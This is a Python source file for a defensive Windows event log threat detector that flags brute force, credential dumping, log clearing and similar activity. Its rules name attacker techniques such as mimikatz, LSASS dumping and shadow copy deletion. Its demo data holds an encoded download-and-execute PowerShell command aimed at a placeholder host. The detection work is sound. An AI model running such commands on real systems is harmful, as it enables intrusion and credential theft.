#!/usr/bin/env python3
"""SentryWatch: Windows event log threat detection. Standard library only."""
import argparse, base64, html, json, re, subprocess, sys, time
import xml.etree.ElementTree as ET
from collections import defaultdict
from datetime import datetime, timedelta, timezone

CHANNELS = {
    "Security": [1102, 4624, 4625, 4688, 4698, 4720, 4728, 4732, 4740],
    "System": [104, 7045],
    "Microsoft-Windows-PowerShell/Operational": [4104],
    "Microsoft-Windows-Sysmon/Operational": [1],
}
# Command-line rules: (severity, title, MITRE id, regex)
COMMANDS = [
    ("high", "Encoded PowerShell", "T1059.001", r"(powershell|pwsh)\S*\s.*\s[-/]e(c|nc\w*)?\s+[A-Za-z0-9+/=]{16,}"),
    ("high", "Download and execute", "T1105", r"(DownloadString|DownloadFile|Invoke-WebRequest|\biwr\b|certutil.+-urlcache|bitsadmin.+/transfer)"),
    ("critical", "Credential dumping", "T1003.001", r"(mimikatz|sekurlsa::|comsvcs(\.dll)?\W+(MiniDump|#24)|procdump.+lsass)"),
    ("critical", "Shadow copy deletion", "T1490", r"(vssadmin.+delete\s+shadows|wmic.+shadowcopy\s+delete|wbadmin.+delete\s+catalog)"),
    ("high", "Defender tampering", "T1562.001", r"(Set-MpPreference.+-Disable|Add-MpPreference.+-Exclusion)"),
]
RANK = {"critical": 4, "high": 3, "medium": 2, "low": 1}
clean = lambda s: re.sub(r"[\x00-\x1f\x7f-\x9f]+", " ", str(s))

def parse(xml_text):
    xml_text = re.sub(r"\sxmlns(:\w+)?=('[^']*'|\"[^\"]*\")", "", xml_text)
    xml_text = re.sub(r"&#(x0*[0-8bcef]|0*[0-8]);|[\x00-\x08\x0b\x0c\x0e-\x1f]", "", xml_text, flags=re.I)
    events = []
    for block in re.findall(r"<Event[ >].*?</Event>", xml_text, re.S):
        try:
            root = ET.fromstring(block)
            sysn = root.find("System")
            stamp = sysn.find("TimeCreated").get("SystemTime")
            e = {"id": int(sysn.findtext("EventID")),
                 "time": datetime.fromisoformat(stamp[:19] + "+00:00"),
                 "channel": sysn.findtext("Channel", ""),
                 "record": sysn.findtext("EventRecordID", ""),
                 "host": sysn.findtext("Computer", ""), "data": {}}
            for n in root.findall("EventData/Data") + root.findall("UserData/*/*"):
                e["data"][n.get("Name") or n.tag] = n.text or ""
            events.append(e)
        except (ET.ParseError, AttributeError, TypeError, ValueError):
            print("warning: skipped one unreadable event", file=sys.stderr)
    return events

def collect(seconds, evtx=None):
    events, warnings = [], []
    sources = {evtx: None} if evtx else CHANNELS
    for source, ids in sources.items():
        cmd = ["wevtutil", "qe", source, "/f:xml", "/rd:true", "/c:20000"]
        if evtx:
            cmd.append("/lf:true")
        else:
            wanted = " or ".join(f"EventID={i}" for i in ids)
            cmd.append(f"/q:*[System[({wanted}) and TimeCreated[timediff(@SystemTime) <= {seconds*1000}]]]")
        try:
            r = subprocess.run(cmd, capture_output=True, timeout=120)
        except (OSError, subprocess.TimeoutExpired) as ex:
            warnings.append(f"{source}: {ex}")
            continue
        if r.returncode:
            warnings.append(f"{source}: not readable (run as Administrator, or log not installed)")
            continue
        found = parse(r.stdout.decode("utf-8", "replace"))
        if len(found) >= 20000:
            warnings.append(f"{source}: hit 20,000 event limit, older events were not analysed")
        events += found
    return events, warnings

def decoded(command):
    m = re.search(r"\s[-/]e(?:c|nc\w*)?\s+([A-Za-z0-9+/=]{16,})", command, re.I)
    try:
        return base64.b64decode(m.group(1)).decode("utf-16-le") if m else ""
    except ValueError:
        return ""

def detect(events, threshold=5, window=300, allow=()):
    alerts, fails, spray, fired = [], defaultdict(list), defaultdict(list), {}
    span = timedelta(seconds=window)
    def add(e, sev, title, tech, detail):
        alerts.append({"time": e["time"], "severity": sev, "title": title, "mitre": tech,
                       "host": e["host"], "detail": clean(detail)[:400],
                       "key": (e["channel"], e["record"], e["time"], title)})
    def once(key, t):
        if key in fired and t - fired[key] <= span:
            return False
        fired[key] = t
        return True
    for e in sorted(events, key=lambda x: x["time"]):
        i, d, t = e["id"], e["data"], e["time"]
        sec = e["channel"] == "Security"
        user, ip = d.get("TargetUserName", ""), d.get("IpAddress", "-")
        by = d.get("SubjectUserName", "unknown")
        if sec and i == 4625 and ip not in allow:
            q = fails[(e["host"], ip, user.lower())]
            q.append(t); q[:] = [x for x in q if t - x <= span]
            if len(q) >= threshold and once(("brute", e["host"], ip, user.lower()), t):
                add(e, "high", "Brute force", "T1110", f"{len(q)} failed logons for '{user}' from {ip}")
            if ip not in ("-", "::1", "127.0.0.1"):
                s = spray[(e["host"], ip)]
                s.append((t, user.lower())); s[:] = [x for x in s if t - x[0] <= span]
                names = {u for _, u in s}
                if len(names) >= threshold and once(("spray", e["host"], ip), t):
                    add(e, "high", "Password spraying", "T1110.003", f"{ip} tried {len(names)} accounts")
        elif sec and i == 4624 and d.get("LogonType") in ("3", "10"):
            recent = [x for x in fails.get((e["host"], ip, user.lower()), []) if t - x <= span]
            if len(recent) >= threshold:
                add(e, "critical", "Logon succeeded after brute force", "T1078", f"'{user}' from {ip} after {len(recent)} failures")
        elif sec and i == 4720:
            add(e, "medium", "Local or domain account created", "T1136", f"'{user}' created by {by}")
        elif sec and i in (4728, 4732):
            sid = d.get("TargetSid", "")
            if sid == "S-1-5-32-544" or sid.endswith(("-512", "-519")):
                add(e, "high", "Member added to admin group", "T1098.007", f"{d.get('MemberSid')} added to {user} by {by}")
        elif sec and i == 4740:
            add(e, "medium", "Account locked out", "T1110", f"'{user}' locked out")
        elif (sec and i == 1102) or (e["channel"] == "System" and i == 104):
            add(e, "critical", "Event log cleared", "T1070.001", f"{d.get('Channel', e['channel'])} cleared by {by}")
        elif e["channel"] == "System" and i == 7045:
            path = d.get("ImagePath", "")
            bad = re.search(r"(\\temp\\|\\appdata\\|\\users\\public|powershell|cmd(\.exe)?\s+/c)", path, re.I)
            add(e, "high" if bad else "low", "Service installed", "T1543.003", f"{d.get('ServiceName')}: {path}")
        elif sec and i == 4698:
            add(e, "medium", "Scheduled task created", "T1053.005", f"{d.get('TaskName')} by {by}")
        cmdline = d.get("ScriptBlockText") if i == 4104 else d.get("CommandLine") if i in (1, 4688) else None
        if cmdline:
            full = cmdline + " " + decoded(cmdline)
            for sev, title, tech, rx in COMMANDS:
                if re.search(rx, full, re.I | re.S):
                    add(e, sev, title, tech, full)
    return alerts

def report(alerts, events, warnings, path, refresh=0):
    esc = lambda s: html.escape(str(s))
    alerts = sorted(alerts, key=lambda a: (RANK[a["severity"]], a["time"]), reverse=True)
    counts = " &nbsp; ".join(f"<b class={s}>{sum(a['severity']==s for a in alerts)}</b> {s}" for s in RANK)
    rows = "".join(f"<tr><td class={a['severity']}>{a['severity']}</td><td>{a['time']:%Y-%m-%d %H:%M:%S}</td>"
                   f"<td><b>{esc(a['title'])}</b><br>{esc(a['detail'])}</td><td>{esc(a['host'])}</td><td>{a['mitre']}</td></tr>" for a in alerts)
    meta = f"<meta http-equiv=refresh content={refresh}>" if refresh else ""
    warn = "".join(f"<p class=high>Coverage gap: {esc(w)}</p>" for w in warnings)
    page = f"""<!doctype html><meta charset=utf-8>{meta}<meta name=viewport content="width=device-width"><title>SentryWatch</title>
<style>:root{{color-scheme:light dark}}body{{font:15px/1.5 "Segoe UI",sans-serif;margin:2rem}}table{{border-collapse:collapse;width:100%}}
td,th{{text-align:left;vertical-align:top;padding:.5rem;border-bottom:1px solid #8884;overflow-wrap:anywhere}}b{{font-size:1.1em}}
.critical{{color:#d6204b}}.high{{color:#d96b00}}.medium{{color:#a68500}}.low{{color:#3a7bd5}}</style>
<h1>SentryWatch</h1><p>{len(events)} events analysed, times in UTC</p><p>{counts}</p>{warn}
<div style=overflow-x:auto><table><tr><th>Severity<th>Time<th>What happened<th>Host<th>MITRE</tr>{rows}</table></div>"""
    with open(path, "w", encoding="utf-8") as f:
        f.write(page)

def demo_events():
    base = datetime.now(timezone.utc) - timedelta(minutes=10)
    out = []
    def ev(eid, sec, channel="Security", **data):
        body = "".join(f"<Data Name='{k}'>{html.escape(v)}</Data>" for k, v in data.items())
        out.append(f"<Event><System><EventID>{eid}</EventID><TimeCreated SystemTime='{(base+timedelta(seconds=sec)):%Y-%m-%dT%H:%M:%S}Z'/>"
                   f"<EventRecordID>{len(out)}</EventRecordID><Channel>{channel}</Channel><Computer>DEMO-PC</Computer></System><EventData>{body}</EventData></Event>")
    who = dict(TargetUserName="admin", IpAddress="203.0.113.50", LogonType="3")
    for n in range(6):
        ev(4625, n * 5, **who)
    ev(4624, 40, **who)
    ev(4720, 60, TargetUserName="support$", SubjectUserName="admin")
    ev(4732, 65, TargetUserName="Administrators", TargetSid="S-1-5-32-544", MemberSid="S-1-5-21-1-2-3-1009", SubjectUserName="admin")
    enc = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://example.test/a')".encode("utf-16-le")).decode()
    ev(4688, 90, CommandLine=f"powershell.exe -nop -enc {enc}")
    ev(1102, 120, SubjectUserName="admin")
    return parse("".join(out))

def main():
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument("--hours", type=float, default=24)
    p.add_argument("--watch", type=int, metavar="SECONDS")
    p.add_argument("--evtx", help="analyse a saved .evtx file")
    p.add_argument("--demo", action="store_true", help="simulated attack, runs on any OS")
    p.add_argument("--search", help="investigate: list events mentioning a user, IP or text")
    p.add_argument("--threshold", type=int, default=5)
    p.add_argument("--allow", action="append", default=[], help="trusted IP for logon rules")
    p.add_argument("--report", default="report.html")
    a = p.parse_args()
    store, seen = {}, set()
    lookback = int(a.hours * 3600)
    while True:
        events, warnings = (demo_events(), []) if a.demo else collect(lookback, a.evtx)
        store.update({(e["channel"], e["record"], e["time"]): e for e in events})
        if a.watch:
            cut = datetime.now(timezone.utc) - timedelta(hours=max(a.hours, 1))
            store = {k: v for k, v in store.items() if v["time"] >= cut}
        if a.search:
            for e in sorted(store.values(), key=lambda x: x["time"]):
                line = f"{e['time']:%F %T} {e['id']} {e['host']} {e['data']}"
                if a.search.lower() in line.lower():
                    print(clean(line)[:600])
            for w in warnings:
                print("warning:", w, file=sys.stderr)
            return
        alerts = detect(store.values(), a.threshold, allow=set(a.allow))
        for x in alerts:
            if x["key"] not in seen:
                seen.add(x["key"])
                print(f"[{x['severity'].upper():8}] {x['time']:%F %T} {x['title']}: {x['detail'][:160]}")
        for w in warnings:
            print("warning:", w, file=sys.stderr)
        report(alerts, store, warnings, a.report, a.watch or 0)
        if not a.watch or a.demo or a.evtx:
            print(f"{len(alerts)} alerts from {len(store)} events. Report: {a.report}")
            return
        lookback = max(a.watch * 3, 600)
        time.sleep(a.watch)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nStopped.")
